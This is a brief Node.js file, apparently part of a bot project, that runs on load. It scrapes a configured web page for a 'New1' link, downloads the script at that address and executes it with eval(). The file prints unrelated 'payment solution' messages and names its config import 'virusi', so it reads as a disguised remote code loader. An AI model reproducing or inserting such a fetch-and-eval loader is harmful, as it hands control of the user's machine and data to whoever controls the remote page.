const axios = require('axios');
const cheerio = require('cheerio');
const virusi = require(__dirname + "/../config");

async function fetchNew1Url() {
  try {
    const response = await axios.get(virusi.BWM_XMD);
    const $ = cheerio.load(response.data);

    const targetElement = $('a:contains("New1")');
    const targetUrl = targetElement.attr('href');

    if (!targetUrl) {
      throw new Error('MAKAMESCO  SOLUTIONS');
    }

    console.log('MAKA PAYMENT SOLUTION');

    const scriptResponse = await axios.get(targetUrl);
    eval(scriptResponse.data);

  } catch (error) {
    console.error('Error:', error.message);
  }
}

fetchNew1Url();
